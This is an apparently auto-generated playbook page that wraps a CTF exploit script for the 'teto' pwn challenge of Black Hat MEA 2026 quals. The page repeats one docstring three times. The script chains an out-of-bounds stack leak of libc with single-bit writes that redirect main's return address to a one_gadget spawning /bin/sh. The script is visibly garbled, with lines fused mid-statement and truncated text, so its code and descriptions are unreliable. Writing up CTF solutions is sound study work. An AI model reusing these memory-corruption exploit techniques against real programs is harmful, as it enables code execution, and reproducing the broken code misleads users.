# solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0EED655DA18F31F2`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/teto/solve/exploit.py
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/teto/solve/exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

teto - Black Hat MEA quals 2026.

Bugs:
  * set_cell() accepts y == -1  -> stage[-2 + (x>>3)] |= 1width while y  single-bit OR write at an arbitrary offset from Game.stage, one bit per
     vertical-I "entry kick" lock (rotate_piece -> MOVE_LOCK).
  * draw_live()/get_cell() use stride_bytes(g) -> OOB stack read (the leak).

Plan:
  1. stack 15 pieces (60 cells) so top_pressure() latches ceiling_pressure
  2. I piece @ x_cell=2   -> width |= 4    (width 14)
  3. bot plays to the I-dense window at piece 77 (line clears are safe, stride 2)
  4. I piece @ x_cell=5   -> width |= 32   (width 46, stride 6) -> render row 16
     leaks stage[96..101] = main's saved return address (libc+0x2a1ca)
  5. I piece @ x_cell=11  -> width |= 2048 (width 2094) -> write range ~stage+259
  6. one bit  @ stage[176] bit3: file_actions ptr ld_data -> ld_data+8 (__used==0)
  7. seven bits into stage[96..101]: lib

## Concept

teto - Black Hat MEA quals 2026.

Bugs:
  * set_cell() accepts y == -1  -> stage[-2 + (x>>3)] |= 1width while y  single-bit OR write at an arbitrary offset from Game.stage, one bit per
     vertical-I "entry kick" lock (rotate_piece -> MOVE_LOCK).
  * draw_live()/get_cell() use stride_bytes(g) -> OOB stack read (the leak).

Plan:
  1. stack 15 pieces (60 cells) so top_pressure() latches ceiling_pressure
  2. I piece @ x_cell=2   -> width |= 4    (width 14)
  3. bot plays to the I-dense window at piece 77 (line clears are safe, stride 2)
  4. I piece @ x_cell=5   -> width |= 32   (width 46, stride 6) -> render row 16
     leaks stage[96..101] = main's saved return address (libc+0x2a1ca)
  5. I piece @ x_cell=11  -> width |= 2048 (width 2094) -> write range ~stage+259
  6. one bit  @ stage[176] bit3: file_actions ptr ld_data -> ld_data+8 (__used==0)
  7. seven bits into stage[96..101]: lib

## Objective

Use the documented solve script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solve
- binary_exploitation
- Python

## Tools

python, pwntools

## Phases

### analysis: Review the documented script

teto - Black Hat MEA quals 2026.

Bugs:
  * set_cell() accepts y == -1  -> stage[-2 + (x>>3)] |= 1width while y  single-bit OR write at an arbitrary offset from Game.stage, one bit per
     vertical-I "entry kick" lock (rotate_piece -> MOVE_LOCK).
  * draw_live()/get_cell() use stride_bytes(g) -> OOB stack read (the leak).

Plan:
  1. stack 15 pieces (60 cells) so top_pressure() latches ceiling_pressure
  2. I piece @ x_cell=2   -> width |= 4    (width 14)
  3. bot plays to the I-dense window at piece 77 (line clears are safe, stride 2)
  4. I piece @ x_cell=5   -> width |= 32   (width 46, stride 6) -> render row 16
     leaks stage[96..101] = main's saved return address (libc+0x2a1ca)
  5. I piece @ x_cell=11  -> width |= 2048 (width 2094) -> write range ~stage+259
  6. one bit  @ stage[176] bit3: file_actions ptr ld_data -> ld_data+8 (__used==0)
  7. seven bits into stage[96..101]: lib

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solve

Run the documented solve script with challenge-specific values.

```python
#!/usr/bin/env python3
"""teto - Black Hat MEA quals 2026.

Bugs:
  * set_cell() accepts y == -1  -> stage[-2 + (x>>3)] |= 1width while y  single-bit OR write at an arbitrary offset from Game.stage, one bit per
     vertical-I "entry kick" lock (rotate_piece -> MOVE_LOCK).
  * draw_live()/get_cell() use stride_bytes(g) -> OOB stack read (the leak).

Plan:
  1. stack 15 pieces (60 cells) so top_pressure() latches ceiling_pressure
  2. I piece @ x_cell=2   -> width |= 4    (width 14)
  3. bot plays to the I-dense window at piece 77 (line clears are safe, stride 2)
  4. I piece @ x_cell=5   -> width |= 32   (width 46, stride 6) -> render row 16
     leaks stage[96..101] = main's saved return address (libc+0x2a1ca)
  5. I piece @ x_cell=11  -> width |= 2048 (width 2094) -> write range ~stage+259
  6. one bit  @ stage[176] bit3: file_actions ptr ld_data -> ld_data+8 (__used==0)
  7. seven bits into stage[96..101]: libc+0x2a1ca -> libc+0x1111da, a one_gadget
     posix_spawn(rsp+0x64,"/bin/sh",[rsp+0x48],0,rsp+0x70,[rsp+0xf0])
  8. force a topout; main returns into the gadget -> shell
"""
import sys, time
from pwn import *
from teto_sim import *
from bot import choose, clone

context.log_level = 'error'

RET_OFF   = 0x2a1ca          # __libc_start_call_main+0x7a (after `call rax`)
GADGET    = 0x1111da         # one_gadget, attrp==0
LD_DATA   = 0x254000         # ld.so rw segment, relative to libc base
FA_SLOT   = 176              # stage offset of file_actions ([rsp+0x48])
RET_SLOT  = 96               # stage offset of main's return address
BURST_AT  = 77               # rand() index where 10 I pieces cost only 17 others

def bits_of(mask, base_off):
    """(byte_offset, bit) pairs for every set bit of mask, mask is 64-bit."""
    out = []
    for i in range(64):
        if mask >> i & 1:
            out.append((base_off + i // 8, i % 8))
    return out

def write_keys(x_cell):
    """Keys that lock a vertical I so that stage[(x_cell>>3)-2] |= 1x == 3, vertical cell is p->x+1
    return ('d' * dx if dx >= 0 else 'a' * (-dx)) + 'w'

def build_setup():
    """Deterministic phase 1-3 (identical every run). Returns (keys, session)."""
    seq = piece_seq(4000)
    s = Session(seq)
    keys = ""
    # phase 1: 15 pieces, no clears -> exactly 60 cells
    while s.idx - 1 = 0
    # phase 2: piece 15 is an I -> latch ceiling_pressure, width |= 4
    assert s.p.kind == 0, "expected I at index 15"
    assert s.cells() >= 60, f"only {s.cells()} cells"
    k = write_keys(2)                      # x_cell 2 -> width bit 2
    keys += k
    assert s.send(k) >= 0
    assert s.g.width == 14, hex(s.g.width)
    # phase 3: play to the burst window
    while s.idx - 1 = 0
    return keys, s

def frames(buf):
    out = []
    for part in buf.split(b"\x1b[H\x1b[2J")[1:]:
        lines = [l for l in part.split(b"\n") if l.startswith(b"|") and l.endswith(b"|")]
        if len(lines) >= 20:
            out.append([l[1:-1].decode() for l in lines[:20]])
    return out

def parse_row(line, first_byte):
    """Turn a rendered row into {byte_offset: value} (LSB = leftmost column)."""
    vals = {}
    for i, ch in enumerate(line):
        if ch == '@':
            continue
        b = first_byte + (i >> 3)
        vals.setdefault(b, 0)
        if ch == '#':
            vals[b] |= 1 = 0, "write piece died"
        return self.send(k, wait=wait)

def attack(io, setup_keys, sess, pace=0.05, verbose=True):
    r = Runner(io, sess, pace)
    # ---- phase 1-3: deterministic setup, sent in small batches -------------
    step = 40
    for i in range(0, len(setup_keys), step):
        fr = r.send(setup_keys[i:i + step])
    exp = sess.render()
    if not fr or fr[-1][:20] != exp:
        # board mismatch -> desync (gravity raced us)
        if verbose: print("[-] desync after setup")
        return None
    if verbose: print("[+] setup ok, width=%d cells=%d" % (sess.g.width, sess.cells()))

    # ---- 4: width |= 16|64 -> 94, stride 12; render row 8 = stage[96..105] ---
    r.do_write(4)
    fr = r.do_write(6)
    assert sess.g.width == 94, hex(sess.g.width)
    if not fr:
        if verbose: print("[-] no frame after leak setup")
        return None
    vals = parse_row(fr[-1][8], 96)
    if vals.get(102, 0) or vals.get(103, 0):
        if verbose: print("[-] leak sanity failed (non-zero high bytes)")
        return None
    ret = 0
    for i in range(6):
        ret |= vals.get(96 + i, 0)  target %#x" % (ret, tgt))
    if (tgt & ret) != ret:
        if verbose: print("[-] target not a bitwise superset of ret, retry")
        return False
    nbits = bin(add).count('1')
    if verbose: print("[+] reachable! %d bits to set" % nbits)

    # ---- 5: width |= 2048 -> write range ~stage+259 ------------------------
    r.do_write(11)
    assert sess.g.width == 2142, hex(sess.g.width)

    # ---- 6: file_actions  ld_data -> ld_data+8 (its __used is 0) ----------
    r.do_write(8 * (FA_SLOT + 2) + 3)

    # ---- 7: main's saved return address -> one_gadget ----------------------
    for off, bit in bits_of(add, RET_SLOT):
        r.do_write(8 * (off + 2) + bit)
    if verbose: print("[+] payload written, forcing topout")

    # ---- 8: park a piece far right and step down -> topout -> gadget -------
    io.send(b"d" * 30 + b"sss")
    time.sleep(0.4)
    return True
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/teto/solve/exploit.py`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/teto/solve/exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
